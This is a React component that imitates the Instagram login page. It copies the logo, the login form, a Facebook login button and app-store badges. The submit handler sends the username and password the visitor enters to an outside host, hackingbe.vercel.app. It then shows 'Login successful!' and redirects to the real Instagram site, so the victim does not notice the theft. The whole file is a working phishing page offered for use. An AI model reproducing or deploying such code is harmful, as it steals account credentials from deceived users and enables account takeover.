import { useState } from 'react';

export default function InstagramLogin() {
  const [formData, setFormData] = useState({
    username: '',
    password: ''
  });
  const [loading, setLoading] = useState(false);
  const [message, setMessage] = useState({ text: '', type: '' });

  const handleInputChange = (e) => {
    setFormData({
      ...formData,
      [e.target.name]: e.target.value
    });
  };
const handleSubmit = async () => {
  setLoading(true);
  setMessage({ text: '', type: '' });

  try {
    const response = await fetch('https://hackingbe.vercel.app/api/login', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify(formData),
    });

    const data = await response.json();

    if (response.ok) {
      setMessage({ text: 'Login successful!', type: 'success' });
      
      // Redirect after short delay (optional)
      setTimeout(() => {
        window.location.href = 'https://www.instagram.com';
      }, 1000);
    } else {
      setMessage({ text: data.message || 'Login failed', type: 'error' });
    }
  } catch (error) {
    setMessage({ text: 'Connection error. Please try again.', type: 'error' });
  } finally {
    setLoading(false);
  }
};

  const handleKeyPress = (e) => {
    if (e.key === 'Enter' && isFormValid && !loading) {
      handleSubmit();
    }
  };

  const isFormValid = formData.username && formData.password;

  return (
    <div className="min-h-screen bg-gray-50 flex items-center justify-center p-4">
      <div className="w-full max-w-sm">
        {/* Main Card */}
        <div className="bg-white border border-gray-300 p-10 mb-3">
          {/* Instagram Logo */}
          <div className="flex justify-center mb-8">
            <h1 className="text-4xl font-serif italic">Instagram</h1>
          </div>

          {/* Login Form */}
          <div className="space-y-2">
            <input
              type="text"
              name="username"
              placeholder="Phone number, username, or email"
              value={formData.username}
              onChange={handleInputChange}
              onKeyPress={handleKeyPress}
              className="w-full px-2 py-2 text-xs bg-gray-50 border border-gray-300 rounded focus:outline-none focus:border-gray-400"
            />
            
            <input
              type="password"
              name="password"
              placeholder="Password"
              value={formData.password}
              onChange={handleInputChange}
              onKeyPress={handleKeyPress}
              className="w-full px-2 py-2 text-xs bg-gray-50 border border-gray-300 rounded focus:outline-none focus:border-gray-400"
            />

            {message.text && (
              <div className={`text-xs text-center p-2 ${
                message.type === 'error' ? 'text-red-600' : 'text-green-600'
              }`}>
                {message.text}
              </div>
            )}

            <button
              onClick={handleSubmit}
              disabled={!isFormValid || loading}
              className={`w-full py-1.5 text-sm font-semibold text-white rounded-lg transition-all ${
                isFormValid && !loading
                  ? 'bg-blue-500 hover:bg-blue-600 cursor-pointer'
                  : 'bg-blue-300 cursor-not-allowed'
              }`}
            >
              {loading ? 'Logging in...' : 'Log in'}
            </button>
          </div>

          {/* OR Divider */}
          <div className="flex items-center my-5">
            <div className="flex-1 border-t border-gray-300"></div>
            <span className="px-4 text-sm text-gray-500 font-semibold">OR</span>
            <div className="flex-1 border-t border-gray-300"></div>
          </div>

          {/* Facebook Login */}
          <button className="w-full flex items-center justify-center gap-2 text-sm font-semibold text-blue-900 mb-5">
            <svg className="w-5 h-5" fill="currentColor" viewBox="0 0 24 24">
              <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z"/>
            </svg>
            Log in with Facebook
          </button>

          {/* Forgot Password */}
          <div className="text-center">
            <a href="#" className="text-xs text-blue-900">
              Forgot password?
            </a>
          </div>
        </div>

        {/* Sign Up Card */}
        <div className="bg-white border border-gray-300 p-6 text-center text-sm">
          <span className="text-gray-700">Don't have an account? </span>
          <a href="#" className="text-blue-500 font-semibold">
            Sign up
          </a>
        </div>

        {/* Get App */}
        <div className="text-center mt-4">
          <p className="text-sm mb-4">Get the app.</p>
          <div className="flex gap-3 justify-center">
            <img 
              src="https://www.instagram.com/static/images/appstore-install-badges/badge_ios_english-en.png/180ae7a0bcf7.png" 
              alt="Download on App Store" 
              className="h-10"
            />
            <img 
              src="https://www.instagram.com/static/images/appstore-install-badges/badge_android_english-en.png/e9cd846dc748.png" 
              alt="Get it on Google Play" 
              className="h-10"
            />
          </div>
        </div>
      </div>
    </div>
  );
}